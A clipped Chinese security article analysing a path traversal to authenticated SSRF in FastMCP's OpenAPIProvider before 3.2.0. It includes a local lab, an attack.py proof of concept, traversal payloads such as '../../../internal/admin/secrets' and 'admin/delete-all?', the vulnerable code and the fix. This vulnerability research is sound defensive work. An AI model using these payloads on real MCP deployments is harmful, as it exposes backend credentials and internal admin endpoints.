---
title: 【微信】FastMCP OpenAPI 路径穿越到认证 SSRF 漏洞分析
source: https://mp.weixin.qq.com/s/i_ByxtcQLSEDg9NvyvNZUA
source_host: mp.weixin.qq.com
clip_date: 2026-12-01T10:21:24+08:00
trace_id: 173e6699-ec04-4ad4-b7a8-cc3aa7b3e155
content_hash: 8ba09e80d70e0f4812f19ee306fdd71a9e8fd6c58fd8b39f808ec3933742ce7e
status: synced
tags:
  - 微信
  - 漏洞分析
  - AI辅助逆向
series: null
feed_source: 公众号聚合·Doonsec
ai_summary: FastMCP <3.2.0 的 OpenAPIProvider 在拼后端 URL 时未编码路径参数并交给 `urljoin`，`../` 可逃出 spec 接口白名单，携带 provider 鉴权头请求后端任意路径，构成认证上下文 SSRF。
ai_summary_style: key-points
images_status:
  total: 10
  succeeded: 10
  failed_urls: []
notion_page_id: 42975244-d011-81d4-ab1f-f55fd94c699e
ioc:
  cves: []
  cwes:
    - CWE-918
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> FastMCP <3.2.0 的 OpenAPIProvider 在拼后端 URL 时未编码路径参数并交给 `urljoin`，`../` 可逃出 spec 接口白名单，携带 provider 鉴权头请求后端任意路径，构成认证上下文 SSRF。
> 
> - **根因代码：** `director.py:213` 用 `str(param_value)` 原样替换占位符，`:216` 将其交 `urljoin`；`../` 被当作目录上跳，爬几级取决于参数前的路径段数。
> - **复现要点：** spec 仅声明 `/api/v1/users/{user_id}`，`user_id="../../../internal/admin/secrets"` 即取得后端 `db_password`、`api_keys`；修复版返回 404（`%2E%2E%2F`）。
> - **边界限制：** 右侧先 `lstrip('/')`，`//evil.com` 无法换主机；危害限于同一后端上 spec 外的内部管理、凭据、可写接口。
> - **参数非末尾：** `/api/v1/users/{id}/profile` 场景在载荷末尾加 `?`，模板尾部被挤入 query，仍干净抵达目标路径。
> - **修复方案：** 3.2.0 改为 `quote(value, safe="").replace(".", "%2E")`；实测仅 `safe=""` 编码掉 `/` 即已足够，额外编码 `.` 属加固。通用原则是拼 path 用 `quote(safe="")`，勿依赖 `urljoin` / `os.path.join` 兜底。

**SecurityPaper** *2026年11月29日 00:09*

本文复现并分析 FastMCP OpenAPIProvider 的一个路径穿越漏洞：它把 OpenAPI spec 里的接口自动变成 MCP 工具暴露给客户端，但拼后端 URL 时路径参数未做 URL 编码，又交给会解析 `../` 的 `urllib.parse.urljoin()` 。 MCP 客户端在一个本该是 `user_id` 的参数里塞 `../` ，就能逃出 spec 划定的接口范围，带着 provider 配好的鉴权头去请求后端任意路径——官方定性为认证上下文下的 SSRF。

## 一、漏洞说明

Advisory 链接：https://github.com/PrefectHQ/fastmcp/security/advisories/GHSA-vv7q-7jx5-f767 \[1\]

FastMCP 的 `OpenAPIProvider` 用来把一份 OpenAPI spec 里声明的后端接口，自动生成成一批 MCP 工具， 交给 MCP 客户端（通常是大模型 / Agent）调用。负责拼最终请求的是 `RequestDirector` 类。问题出在它的 `_build_url()` ：当接口带路径参数（如 `/api/v1/users/{user_id}` ）时，它把参数值 **直接** 替换进模板 字符串，不做任何 URL 编码，随后用 `urllib.parse.urljoin()` 解析出最终 URL。

`urljoin()` 会把 `../` 当成目录上跳。于是一个控制了路径参数的攻击者，可以用路径穿越逃出 spec 本该 限定的接口前缀，去请求后端上任意接口。由于这些请求携带的是 provider 为后端配置的鉴权头 （如 `Authorization: Bearer ...`），攻击者等于拿着服务端的凭据去敲 spec 里根本没暴露的内部接口—— 这就是认证上下文下的 SSRF。OpenAPIProvider 用"只暴露 spec 里那几个接口"来当安全边界，被一个 `../` 彻底绕过。

## 二、基本信息

| 公开时间 | 2026-03-31 |
| --- | --- |
| 编号  | GHSA-vv7q-7jx5-f767 |
| 威胁类型 | 路径穿越 → 认证 SSRF（CWE-918） |
| 严重度 | High |
| 利用条件 | 能驱动 OpenAPI 生成的 MCP 工具调用、控制路径参数 |

## 三、受影响版本

`fastmcp < 3.2.0` ， `3.2.0` 修复。任何用 `OpenAPIProvider` / `FastMCP.from_openapi()` 把带路径参数的 后端接口暴露成 MCP 工具的部署都在范围内。

## 四、影响组件

FastMCP（PrefectHQ/fastmcp）是目前使用最广的 MCP（Model Context Protocol）Python 框架之一， `from_openapi` 是它把现成 REST 后端一键接入 MCP 的常用能力。MCP 则是连接大模型 / Agent 与外部工具、数据源的协议， "把后端接口自动变成工具"正是 Agent 时代很常见的接入方式，这也让这类自动封装的信任边界问题影响面 不小。

## 五、利用条件

1.服务端用 `OpenAPIProvider` / `FastMCP.from_openapi()` 暴露了 **带路径参数** 的接口（ `/x/{id}` 形式）；

2.fastmcp 版本 `< 3.2.0` ；

3.攻击者能驱动这个 MCP 工具的调用——可以是直接连 MCP 服务端的客户端，也可以是一个被提示词注入 带偏的大模型 / Agent；

4.provider 配置了对后端的鉴权（穿越后的请求会继承这份凭据，危害才完整）；

5.后端上存在 spec 之外、值得一打的接口（内部管理、凭据、可写操作等）。

## 六、环境搭建

### 1、环境拓扑

```latex
本机 127.0.0.1
├── 后端服务 backend.py   (uvicorn, 127.0.0.1:8930)
│     ├── GET /api/v1/users/{user_id}     对外接口（会写进 OpenAPI spec）
│     └── GET /internal/admin/secrets     内部接口（不在 spec，需 Bearer 凭据）
└── attack.py             FastMCP.from_openapi(仅声明 users 接口) + MCP 客户端
      └── 出站 httpx 客户端带 Authorization: Bearer svc-internal-token
```

### 2、建两个隔离 venv（漏洞版 / 修复版）

库类漏洞用 venv 锁版本最轻、最稳：

```bash
python3 -m venv .venv-vuln
. .venv-vuln/bin/activate && pip install "fastmcp==3.1.0" fastapi uvicorn && deactivate

python3 -m venv .venv-fixed
. .venv-fixed/bin/activate && pip install "fastmcp==3.2.0" fastapi uvicorn && deactivate
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/39b8fab04fad991d.png)

### 3、后端服务 backend.py

一个对外接口、一个带凭据的内部接口，模拟真实后端：

```python
from fastapi import FastAPI, Header, HTTPException
import uvicorn

app = FastAPI()
ADMIN_TOKEN = "Bearer svc-internal-token"   # MCP provider 配给后端的凭据

@app.get("/api/v1/users/{user_id}")
def get_user(user_id: str):
    return {"endpoint": "public", "user_id": user_id}

@app.get("/internal/admin/secrets")
def admin_secrets(authorization: str = Header(default="")):
    if authorization != ADMIN_TOKEN:
        raise HTTPException(status_code=401, detail="unauthorized")
    return {"endpoint": "INTERNAL-ADMIN", "db_password": "p@ss", "api_keys": ["sk-xxx"]}

if __name__ == "__main__":
    uvicorn.run(app, host="127.0.0.1", port=8930, log_level="warning")
```

### 4、MCP 服务端 + 客户端 attack.py

关键点：OpenAPI spec 里 **只声明了对外的** `/api/v1/users/{user_id}` ，内部接口不在其中；provider 的 出站客户端带着后端凭据。

```python
import asyncio, httpx, fastmcp
from fastmcp import FastMCP, Client

BACKEND = "http://127.0.0.1:8930"
ADMIN_TOKEN = "Bearer svc-internal-token"

OPENAPI = {
    "openapi": "3.1.0", "info": {"title": "user-service", "version": "1.0"},
    "paths": {"/api/v1/users/{user_id}": {"get": {
        "operationId": "get_user",
        "parameters": [{"name": "user_id", "in": "path",
                        "required": True, "schema": {"type": "string"}}],
        "responses": {"200": {"description": "ok"}}}}},
}

async def main():
    client = httpx.AsyncClient(base_url=BACKEND, headers={"Authorization": ADMIN_TOKEN})
    mcp = FastMCP.from_openapi(openapi_spec=OPENAPI, client=client)
    async with Client(mcp) as c:
        for label, val in [("正常调用", "42"),
                           ("穿越", "../../../internal/admin/secrets")]:
            res = await c.call_tool("get_user", {"user_id": val})
            print(label, val, "->", res.data)
    await client.aclose()

asyncio.run(main())
```

### 5、启动后端并验证

```bash
. .venv-vuln/bin/activate && python3 backend.py &   # 后台起后端
sleep 2
curl -s http://127.0.0.1:8930/api/v1/users/42
curl -s -o /dev/null -w "%{http_code}\n" http://127.0.0.1:8930/internal/admin/secrets      # 无凭据
curl -s -H "Authorization: Bearer svc-internal-token" http://127.0.0.1:8930/internal/admin/secrets
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/bf9b8c495420040d.png)

输出：

```latex
{"endpoint":"public","user_id":"42"}
401
{"endpoint":"INTERNAL-ADMIN","db_password":"p@ss","api_keys":["sk-xxx"]}
```

对外接口正常；内部接口没凭据是 401，带对凭据能拿到敏感数据。环境就绪。

## 七、漏洞复现

### 1、漏洞版 3.1.0

后端跑着，在 `.venv-vuln` 里执行 `attack.py` ：

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8d0dbe3c524e9e74.png)

正常参数只能摸到对外的 users 接口。而一个 `user_id='../../../internal/admin/secrets'` ，就让服务端 带着 `Authorization: Bearer svc-internal-token` 去请求了 spec 里根本没暴露的 `/internal/admin/secrets` ， 把数据库密码、API key 原样拿了回来。

### 2、修复版 3.2.0 对比

同样的后端、同样的 `attack.py` ，只换到 `.venv-fixed` ：

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/a63c8659a8987d76.png)

穿越被挡下：`../` 被编码，请求老实落在 `/api/v1/users/%2E%2E%2F...`，后端没有这个路径，返回 404。

## 八、漏洞分析

### 1、拼 URL 的地方

漏洞代码在 `fastmcp/utilities/openapi/director.py` （3.1.0）：

```python
  4  from urllib.parse import urljoin
...
194  def _build_url(
195      self, path_template: str, path_params: dict[str, Any], base_url: str
196  ) -> str:
...
209      url_path = path_template
210      for param_name, param_value in path_params.items():
211          placeholder = f"{{{param_name}}}"
212          if placeholder in url_path:
213              url_path = url_path.replace(placeholder, str(param_value))   # 直接替换，不编码
214
215      # Combine with base URL
216      return urljoin(base_url.rstrip("/") + "/", url_path.lstrip("/"))
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/58a80bd819111887.png)

第 213 行 `str(param_value)` 原样替换进模板， `/` 、`.`、`?` 这些对 URL 有特殊含义的字符全被当普通 文本塞进去。第 216 行把结果交给 `urljoin` 。

### 2、为什么 urljoin 会穿

`urljoin` 的语义是"把右边当相对引用，在 base 上解析"，相对引用里的 `../` 就是上跳一级。单独把这一步 拎出来算给自己看，用真实的 `_build_url` （它不依赖实例状态， `object.__new__` 构造即可）：

```python
from fastmcp.utilities.openapi.director import RequestDirector
d = object.__new__(RequestDirector)
base = "http://127.0.0.1:8930/"
tmpl = "/api/v1/users/{user_id}"
for v in ("42", "../../../internal/admin/secrets"):
    print(v, "->", d._build_url(tmpl, {"user_id": v}, base))
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/6ee1d8e5c677ca3f.png)

`/api/v1/users/../../../internal/admin/secrets` 被 `urljoin` 从 `users/` 依次上跳 `users` 、 `v1` 、 `api` 三级到 host 根，再进 `internal/admin/secrets` ，于是逃出了整个 `/api/v1/` 前缀。穿越爬几级，取决于 模板里参数前有几段路径。

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8950b1ef29497e6e.png)

### 3、拼出来的 URL 直接发出去

确认这个字符串不是算完就扔， `director.py` 的 `build_request` 里：

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c082bd3388970112.png)

第 54 行拼出 URL，第 71–73 行直接拿它构造 `httpx.Request` ，中间没有再做规范化或校验。第七节那次打到 `/internal/admin/secrets` 的真实出站请求，就是从这里发出去的。

### 4、根因

一句话： **路径参数未编码直接拼进模板（director.py:213），又用了会解析**`../` **的** `urljoin` \*\* **\*\*（director.py:216），两步一凑，MCP 客户端就能用一个**`../` **逃出 spec 划定的接口范围。** OpenAPIProvider 想用"只暴露 spec 里的接口"当白名单，这个白名单因此作废。

### 5、调用链

```latex
MCP 客户端 call_tool("get_user", {user_id: "../../../internal/admin/secrets"})
  -> OpenAPIProvider 工具执行
     -> RequestDirector.build_request()
        -> _build_url()            # 参数未编码拼模板
           -> urljoin()            # 把 ../ 当目录上跳 -> 逃出前缀
        -> httpx.Request(url=...)  # 带着 provider 的鉴权头
     -> 真实 HTTP 打到后端 /internal/admin/secrets
```

### 6、参数不在末尾时：用? 吞掉模板剩余部分

如果路径参数不在模板末尾，比如 `/api/v1/users/{id}/profile` ，穿越之后模板尾部的 `/profile` 还挂着。 官方 PoC 的办法是在载荷末尾加个 `?`，把后面的内容挤进 query：

```latex
template = /api/v1/users/{id}/profile
id       = ../../../admin/delete-all?
结果     = https://internal-api.svc/admin/delete-all?/profile
```

实测拼出来就是 `.../admin/delete-all?/profile` ， `/profile` 被 `?` 变成查询串的一部分，攻击者仍然 干净地到达 `/admin/delete-all` 。

### 7、攻击面边界（别吹大）

`urljoin` 的右边会先 `lstrip('/')` ，所以想用 `//evil.com` 换主机是不行的，最终请求仍然打在配置的 后端 host 上。真正的危害是：在 **同一个后端** 上，MCP 客户端能摸到 spec 之外的任意路径，而且带着 provider 的凭据。后端的内部管理接口、返回凭据的接口、能改数据的接口，都落在这个被放大的攻击面里。 第七节里拿到 `db_password` / `api_key` 就是这个意思。

### 8、修复分析

3.2.0 改了替换那一步，先编码再拼（ `director.py` ）：

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/0c3da3a8c7215e7c.png)

```diff
-            url_path = url_path.replace(placeholder, str(param_value))
+            safe_value = quote(str(param_value), safe="").replace(".", "%2E")
+            url_path = url_path.replace(placeholder, safe_value)
```

`quote(..., safe="")` 把包括 `/` 在内的所有特殊字符都编码， `/` 变 `%2F` 。斜杠一没，`..%2F..` 在 `urljoin` 看来就是一个普通路径段，不再是目录上跳。

有个细节值得单独说。官方 advisory 给的"建议修复"只写了 `quote(str(param_value), safe="")` ，没有后面 那个 `.replace(".", "%2E")` ；但实际发布的 3.2.0 多加了把 `.` 编码成 `%2E` 。我验证了下这多出来的一步 有没有必要：

```python
from urllib.parse import urljoin, quote
base, v = "https://internal-api.svc/", "../../admin/keys"
only_quote = quote(v, safe="")                          # advisory 建议写法
print(urljoin(base, ("/api/v1/users/" + only_quote).lstrip("/")))
```

![img](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/69716f19988339d8.png)

可以看到，光 `quote(safe="")` 其实就够了：斜杠一旦变 `%2F` ，`..` 之间没有真正的分隔符， `urljoin` 不会再把它当目录跳。发布版额外编码 `.` 更像一层加固——多挡一类边角情况，谈不上必需，但也没坏处。 修这类问题，关键是把分隔符 `/` 编码掉，而不是盯着 `.` 过滤。

### 9、举一反三

凡是"模板 + 用户输入拼 URL / 拼路径"的地方，用户那部分一定要按所在位置编码：拼进 path 用 `quote(safe="")` ，别指望后面的 `urljoin` 、 `os.path.join` 帮你兜底，它们只会忠实地解析 `../` 。审计 MCP / 自动接口代理这类东西时，重点盯参数从入口到最终请求 / 文件操作之间有没有编码和校验，像这里 直接 `str()` 拼进去的，基本就是信号。放在 Agent 场景下更要警惕：驱动工具调用的往往是大模型，参数 可能来自不可信的对话内容或被注入的上下文，等于把"请求打到后端哪个路径"交给了一个容易被带偏的东西。

## 九、修复措施

### 1、安全更新

升级到 `fastmcp >= 3.2.0` ：

```bash
pip install -U "fastmcp>=3.2.0"
```

### 2、临时缓解

1.暂时不用 `from_openapi` 暴露 **带路径参数** 的接口，或只暴露无路径参数的接口；

2.在 provider 的 httpx 客户端上挂一层出站校验（event hook），拒绝解析后越出 base path 前缀的请求；

3.给后端按最小权限发凭据，别让一个 `/users/{id}` 工具的 token 同时能敲 `/internal` 、 `/admin` ；

4.对 MCP 服务端本身做好认证与访问控制，别让任意客户端都能随意驱动工具。

## 参考

•GitHub Advisory（GHSA-vv7q-7jx5-f767）：https://github.com/PrefectHQ/fastmcp/security/advisories/GHSA-vv7q-7jx5-f767 \[2\]

•项目仓库：https://github.com/PrefectHQ/fastmcp \[3\]

•源码 `director.py` ：https://github.com/PrefectHQ/fastmcp/blob/main/src/fastmcp/utilities/openapi/director.py \[4\]

• `urllib.parse.urljoin` 文档：https://docs.python.org/3/library/urllib.parse.html#urllib.parse.urljoin \[5\]

•MCP 协议：https://modelcontextprotocol.io/ \[6\]

### References

`[1]`: *https://github.com/PrefectHQ/fastmcp/security/advisories/GHSA-vv7q-7jx5-f767*  
`[2]`: *https://github.com/PrefectHQ/fastmcp/security/advisories/GHSA-vv7q-7jx5-f767*  
`[3]`: *https://github.com/PrefectHQ/fastmcp*  
`[4]`: *https://github.com/PrefectHQ/fastmcp/blob/main/src/fastmcp/utilities/openapi/director.py*  
`[5]`: *https://docs.python.org/3/library/urllib.parse.html#urllib.parse.urljoin*  
`[6]`: *https://modelcontextprotocol.io/*

漏洞 · 目录
